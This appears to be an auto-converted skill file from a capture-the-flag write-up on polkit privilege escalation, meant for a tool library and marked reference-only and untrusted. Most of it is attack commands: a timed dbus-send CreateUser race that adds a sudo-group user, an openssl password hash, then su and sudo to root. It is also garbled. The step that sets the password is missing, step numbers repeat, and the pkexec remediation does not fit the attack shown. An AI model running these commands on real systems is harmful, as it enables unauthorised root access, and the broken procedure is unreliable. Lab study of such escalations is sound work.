---
id: challenge-polkit-privilege-escalation-1622be
name: polkit privilege escalation
description: Create a new user by sending a dbus message. Then check the new user ID (uid).
category: pwn
triggers: [polkit privilege escalation, general, unknown, polkit, privilege, escalation]
tools: [python, openssl]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-7308b1ba7e1b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# polkit privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-7308b1ba7e1b.json` (`TECH-1CAD28232359BE1A`)
**Source validation:** `imported`

## When to use

- polkit privilege escalation
- general
- Unknown

## Steps

### 1. 1. Send a dbus message to create a new user

Create a new user by sending a dbus message. Then check the new user ID (uid).

```bash
# string:tester: The new user named "tester".
# string:"Tester Account": The description of the new user.
# int32:1: sudo group
dbus-send --system --dest=org.freedesktop.Accounts --type=method_call --print-reply /org/freedesktop/Accounts org.freedesktop.Accounts.CreateUser string:tester string:"Tester Account" int32:1 & sleep 0.005s; kill $!
```

**Expected:** id tester uid=1000(tester) gid=1000(tester) groups=1000(tester),27(sudo)

### 2. 2. Generate a new password hash

Copy the output hash.

```bash
# -6: SHA512
openssl passwd -6 password123
```

**Expected:** output hash.

### 3. 4. Switch the new user

Enter the password you created e.g. “password123”. Now change to root .

```bash
su tester
```

### 4. 4. Switch the new user (command 2)

Enter the password you created e.g. “password123”. Now change to root .

```bash
sudo -s
# or
sudo su root
```

### 5. Remediations

To avoid the vulnerability, unset setuid from the pkexec executable. Or simply upgrade the apt packages in most of distributions which are patched for the vulnerability.

```bash
sudo chmod 0755 /usr/bin/pkexec
# or
sudo chmod 0755 `which pkexec`
```

### 6. Remediations (command 2)

To avoid the vulnerability, unset setuid from the pkexec executable. Or simply upgrade the apt packages in most of distributions which are patched for the vulnerability.

```bash
sudo apt update && sudo apt upgrade
```

## Placeholders to review

`SHA512`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
